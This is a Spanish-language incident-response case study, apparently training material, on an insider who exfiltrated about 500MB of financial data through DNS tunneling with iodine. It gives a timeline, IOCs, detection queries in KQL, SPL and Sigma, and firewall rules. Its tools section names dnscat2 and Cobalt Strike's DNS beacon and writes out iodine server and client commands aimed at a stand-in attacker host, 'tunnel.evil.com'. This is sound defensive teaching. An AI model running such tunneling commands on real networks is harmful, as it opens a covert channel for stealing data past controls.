---
created: 2025-02-05
type: incident
incident_type: data-exfiltration
severity: high
status: resolved
ttd: 48 hours
ttr: 12 hours
tags:
  - incidente
  - caso-estudio
  - exfiltration
  - dns
  - tunneling
  - covert-channel
mitre_tactics:
  - Command and Control
  - Exfiltration
mitre_techniques:
  - T1071.004
  - T1048.001
---

# Caso 030: Data Exfiltration via DNS Tunneling

## Resumen Ejecutivo

| Campo | Valor |
|-------|-------|
| Fecha Deteccion | 2025-02-05 10:00 UTC |
| Fuente de Alerta | DNS Analytics - Anomaly Detection |
| Tipo de Incidente | Data Exfiltration - DNS Tunneling |
| Sistemas Afectados | 1 workstation, datos financieros |
| Impacto | ~500MB datos exfiltrados |
| Estado Final | Resuelto - Threat actor identificado |

### Descripcion

Un insider malicioso utilizo DNS tunneling para exfiltrar datos financieros confidenciales. El atacante interno instalo una herramienta de DNS tunneling (iodine) para bypassear controles de red y exfiltrar archivos codificados en queries DNS hacia un servidor externo bajo su control. La anomalia fue detectada mediante analisis de patrones DNS inusuales.

---

## Timeline del Incidente

| Timestamp (UTC) | Evento | Fuente | Observaciones |
|-----------------|--------|--------|---------------|
| 2025-02-01 | Instalacion de iodine | EDR (retrospectivo) | Usuario: jfinance |
| 2025-02-01-04 | Exfiltracion gradual | DNS logs | ~50-100MB/dia |
| 2025-02-05 10:00 | Alerta de anomalia DNS | DNS Analytics | Alto volumen TXT |
| 2025-02-05 10:30 | SOC investiga | Investigation | Patron confirmado |
| 2025-02-05 11:00 | Dominio C2 identificado | Analysis | data.exfil-srv[.]xyz |
| 2025-02-05 11:30 | Workstation aislada | Containment | Desconexion de red |
| 2025-02-05 12:00 | Usuario identificado | HR coordination | jfinance |
| 2025-02-05 14:00 | Forensics iniciado | IR Team | Disk/memory acquisition |
| 2025-02-05 16:00 | Datos exfiltrados identificados | Analysis | Financial reports |
| 2025-02-05 18:00 | Usuario confrontado | HR/Legal | Admitio actividad |
| 2025-02-05 20:00 | Acceso revocado | IT | Todas las cuentas |
| 2025-02-05 22:00 | Incidente cerrado (tecnico) | SOC | Legal continua |

---

## Indicadores de Compromiso (IOCs)

### Dominios DNS Tunneling

```
data.exfil-srv[.]xyz          # C2 principal
*.data.exfil-srv[.]xyz        # Subdominios con data encoded

# Ejemplos de queries
aGVsbG8gd29ybGQ.data.exfil-srv[.]xyz  # base64 en subdominio
ZmlsZV9kYXRhXzAwMQ.data.exfil-srv[.]xyz
```

### IPs del C2

```
45.33.32.100    # Nameserver del dominio malicioso
```

### Hashes de Herramientas

```
# iodine client (DNS tunneling tool)
MD5: 5a8b9c7d6e4f3a2b1c0d9e8f7a6b5c4d
SHA256: bb22cc33dd44ee55ff66aa77bb88cc99dd00ee11ff22aa33bb44cc55dd66ee77

# Script de exfiltracion personalizado
MD5: 1d2e3f4a5b6c7d8e9f0a1b2c3d4e5f6a
SHA256: cc33dd44ee55ff66aa77bb88cc99dd00ee11ff22aa33bb44cc55dd66ee77ff88
```

### Patrones DNS

```
# Caracteristicas anomalas detectadas:
- Query length promedio: 180+ caracteres
- Tipo predominante: TXT records
- Volumen: 10,000+ queries/hora
- Entropia alta en subdominios
- Patron de comunicacion bidireccional
```

---

## Analisis

### Alerta Inicial

**Descripcion:** El sistema de DNS Analytics detecto un patron anomalo: un workstation estaba generando miles de queries DNS con subdominios de alta entropia hacia un dominio no categorizado.

**Fuente:** Cisco Umbrella + custom analytics

**Severidad Inicial:** Medium → High (post confirmacion de exfiltracion)

### Investigacion

#### Que es DNS Tunneling?

```
DNS Tunneling permite encapsular datos en queries/respuestas DNS.

Query normal:
example.com → A record → 93.184.216.34

DNS Tunnel:
[base64_encoded_data].malicious.com → TXT record → [encoded_response]

Ventajas para atacante:
- DNS raramente bloqueado
- Dificil de detectar sin analisis especial
- Bypasea muchos controles de red
- Funciona incluso con internet limitado
```

#### Mecanismo del Ataque

```
WORKSTATION (jfinance)
    │
    │ 1. Datos codificados en base64
    │ 2. Split en chunks de 63 bytes
    │ 3. Enviados como subdomain labels
    ▼
DNS QUERY: aGVsbG8gd29ybGQ.data.exfil-srv[.]xyz
    │
    ▼
CORPORATE DNS RESOLVER
    │
    │ Forwards query (no inspeccion)
    ▼
EXTERNAL DNS (Recursive)
    │
    ▼
ATTACKER'S NAMESERVER (45.33.32.100)
    │
    │ Decodifica datos
    │ Responde con comandos en TXT
    ▼
RESPONSE: TXT "Y29udGludWU="  (continue)
```

#### Datos Exfiltrados

```
Archivos identificados:
├── Q4-2024-Financial-Report.xlsx (15MB)
├── Budget-2025-Draft.xlsx (8MB)
├── Salary-Report-Confidential.pdf (2MB)
├── Customer-List-Premium.csv (45MB)
├── Contracts/ (folder, ~200MB)
│   ├── Vendor-Contract-001.pdf
│   ├── Client-Agreement-ABC.docx
│   └── ... (50+ archivos)
└── Strategic-Plan-2025.pptx (30MB)

Total estimado: ~500MB en 4 dias
```

#### Actividad del Insider

```
Dia 1 (2025-02-01):
- 09:00: Descarga iodine de GitHub (via browser)
- 09:15: Configura cliente DNS tunnel
- 10:00: Prueba conexion al servidor C2
- 14:00-18:00: Exfiltra primeros archivos

Dia 2-4 (2025-02-02-04):
- Exfiltracion gradual durante horario laboral
- ~100MB por dia
- Actividad camuflada con trabajo normal

Dia 5 (2025-02-05):
- 08:00: Ultimo batch de exfiltracion
- 10:00: Detectado por SOC
- 11:30: Contenido
```

### Root Cause Analysis

**Causa raiz:**
1. Empleado descontento con acceso a datos sensibles
2. DNS egress no inspeccionado
3. Falta de DLP (Data Loss Prevention)
4. Monitoreo de DNS insuficiente

**Motivacion del Insider:**
- Recientemente paso por alto para promocion
- Planeaba vender datos a competencia
- Usaba conocimientos tecnicos para ocultar actividad

---

## Acciones Tomadas

### Fase 1: Deteccion e Identificacion

- [x] Alerta de DNS anomaly investigada
- [x] Patron de tunneling confirmado
- [x] Workstation origen identificada
- [x] Usuario asociado identificado

### Fase 2: Contencion

- [x] Workstation desconectada de red
- [x] Dominio C2 bloqueado en DNS
- [x] Cuenta de usuario deshabilitada
- [x] Acceso fisico revocado (badge)

### Fase 3: Erradicacion

- [x] Herramienta de tunneling removida
- [x] Verificar otros sistemas del usuario
- [x] Revisar accesos compartidos
- [x] Buscar persistence adicional

### Fase 4: Recuperacion

- [x] Monitoreo DNS enhanced
- [x] DNS filtering implementado
- [x] DLP solucion evaluada
- [x] Review de accesos a datos sensibles

---

## Evidencia Recolectada

| Tipo | Descripcion | Hash | Ubicacion |
|------|-------------|------|-----------|
| Disk | Imagen forense de workstation | SHA256: a1b2... | /evidence/caso030/disk.e01 |
| Memory | RAM dump | SHA256: c3d4... | /evidence/caso030/memory.raw |
| Logs | DNS query logs (4 dias) | SHA256: e5f6... | /evidence/caso030/dns_logs/ |
| Software | iodine client | SHA256: g7h8... | /evidence/caso030/tools/ |
| Files | Lista de archivos exfiltrados | SHA256: i9j0... | /evidence/caso030/file_list.txt |

---

## Mapeo MITRE ATT&CK

| Tactica | Tecnica | ID | Evidencia |
|---------|---------|-----|-----------|
| Initial Access | Insider Threat | T1200 (related) | Empleado legitimo |
| Execution | User Execution | T1204 | Ejecucion de iodine |
| Defense Evasion | Protocol Tunneling | T1572 | DNS como covert channel |
| Collection | Data from Local System | T1005 | Archivos financieros |
| Exfiltration | Exfiltration Over Alternative Protocol | T1048.001 | DNS tunneling |
| Command and Control | DNS | T1071.004 | C2 via DNS |

---

## Lecciones Aprendidas

### Que funciono bien?

- DNS Analytics detecto la anomalia
- Respuesta fue coordinada (IT, HR, Legal)
- Evidencia preservada correctamente
- Insider confrontado con evidencia solida

### Que se puede mejorar?

- DNS deberia ser inspeccionado/filtrado
- DLP deberia estar implementado
- Monitoreo de empleados con acceso sensible
- Background checks mas frecuentes

### Recomendaciones

- [x] Implementar DNS filtering (block uncategorized)
- [x] DNS over HTTPS blocked/controlled
- [x] Alertas para DNS high-entropy
- [ ] Implementar DLP solution
- [ ] UEBA (User Entity Behavior Analytics)
- [ ] Insider Threat program formal
- [ ] Regular access reviews
- [ ] Exit interviews con monitoreo

---

## Deteccion de DNS Tunneling

### Indicadores Clave

```
1. VOLUMEN
   - Queries por hora > 1000 (usuario normal)
   - Bytes enviados en DNS anormal

2. ENTROPIA
   - Subdominios aleatorios
   - Longitud de query > 100 caracteres

3. RECORD TYPES
   - TXT records inusuales
   - NULL records
   - CNAME chains largos

4. TIMING
   - Queries regulares (beaconing)
   - Actividad fuera de horario

5. DOMAINS
   - Nuevos o no categorizados
   - Registrados recientemente
   - WHOIS privacy
```

### KQL Detection

```kql
// DNS Tunneling - High Entropy Subdomains
DnsEvents
| where TimeGenerated > ago(24h)
| extend SubdomainLength = strlen(split(Name, ".")[0])
| where SubdomainLength > 50
| summarize
    QueryCount = count(),
    AvgSubdomainLen = avg(SubdomainLength),
    UniqueSubdomains = dcount(Name)
    by ClientIP, bin(TimeGenerated, 1h)
| where QueryCount > 500 and AvgSubdomainLen > 40

// TXT Record Anomaly
DnsEvents
| where QueryType == "TXT"
| summarize TxtCount = count() by ClientIP, bin(TimeGenerated, 1h)
| where TxtCount > 100
```

### Splunk SPL

```spl
index=dns
| eval subdomain_length=len(mvindex(split(query, "."), 0))
| where subdomain_length > 50
| stats count as query_count, avg(subdomain_length) as avg_len by src_ip
| where query_count > 500 AND avg_len > 40
```

### Sigma Rule

```yaml
title: Potential DNS Tunneling
id: caso030-001
status: experimental
description: Detects potential DNS tunneling based on query characteristics
logsource:
    category: dns
detection:
    selection:
        dns.question.type:
            - TXT
            - NULL
    filter:
        dns.question.name|re: '^[a-zA-Z0-9]{50,}\.'
    condition: selection and filter
    timeframe: 1h
    threshold:
        count: 100
level: high
```

---

## Tools de DNS Tunneling

### Herramientas Comunes

```
IODINE
- Mas popular
- Soporta multiples encodings
- Compresion de datos

DNSCAT2
- C2 features integradas
- Shell interactivo
- Encriptacion built-in

DNS2TCP
- Simple y efectivo
- TCP sobre DNS

COBALTSTRIKE DNS BEACON
- Beacon comercial
- Muy sigiloso
- Jitter configurable
```

### Comandos de iodine

```bash
# Server side (atacante)
iodined -f -c -P password 10.0.0.1 tunnel.evil.com

# Client side (victima)
iodine -f -P password tunnel.evil.com

# El tunel crea interfaz dns0 con IP del rango configurado
# Trafico TCP/IP normal puede pasar por el tunel DNS
```

---

## Prevencion de DNS Tunneling

### Controles de Red

```
1. DNS FILTERING
   - Bloquear dominios no categorizados
   - Bloquear TLDs sospechosos
   - Whitelist de dominios permitidos (extremo)

2. DNS INSPECTION
   - Proxy DNS con inspeccion profunda
   - Analisis de entropia en tiempo real
   - Machine learning para anomalias

3. LIMITAR DNS
   - Solo DNS corporativo permitido
   - Block DoH/DoT no autorizado
   - Rate limiting de queries

4. MONITOREO
   - Alertas de volumen anomalo
   - Alertas de record types inusuales
   - Baseline de comportamiento normal
```

### Ejemplo Firewall Rule

```bash
# Bloquear DNS directo a Internet (solo via corporate DNS)
iptables -A OUTPUT -p udp --dport 53 -d ! 10.0.0.53 -j DROP
iptables -A OUTPUT -p tcp --dport 53 -d ! 10.0.0.53 -j DROP

# Bloquear DoH conocidos
iptables -A OUTPUT -d 1.1.1.1 -p tcp --dport 443 -j DROP
iptables -A OUTPUT -d 8.8.8.8 -p tcp --dport 443 -j DROP
```

---

## Consideraciones Legales

### Insider Threat

```
ASPECTOS LEGALES:
- Violacion de politicas de la empresa
- Robo de secretos comerciales
- Posible cargo criminal

EVIDENCIA REQUERIDA:
- Logs mostrando actividad
- Archivos exfiltrados identificados
- Intencion demostrada
- Cadena de custodia mantenida

ACCIONES:
- Terminacion inmediata
- Referencia a autoridades
- Demanda civil potencial
```

---

## Referencias

- [[05-Tipos-Ataques/02-Network-Attacks/DNS-Tunneling|Modulo: DNS Tunneling]]
- [[06-Logs-Analisis/03-Network-Logs/DNS-Logs|Modulo: DNS Logs]]
- [[Recursos/Cheatsheets/Network-Protocols|Cheatsheet: Network Protocols]]
- [SANS: Detecting DNS Tunneling](https://www.sans.org/white-papers/detecting-dns-tunneling)
- [iodine DNS Tunnel](https://github.com/yarrick/iodine)
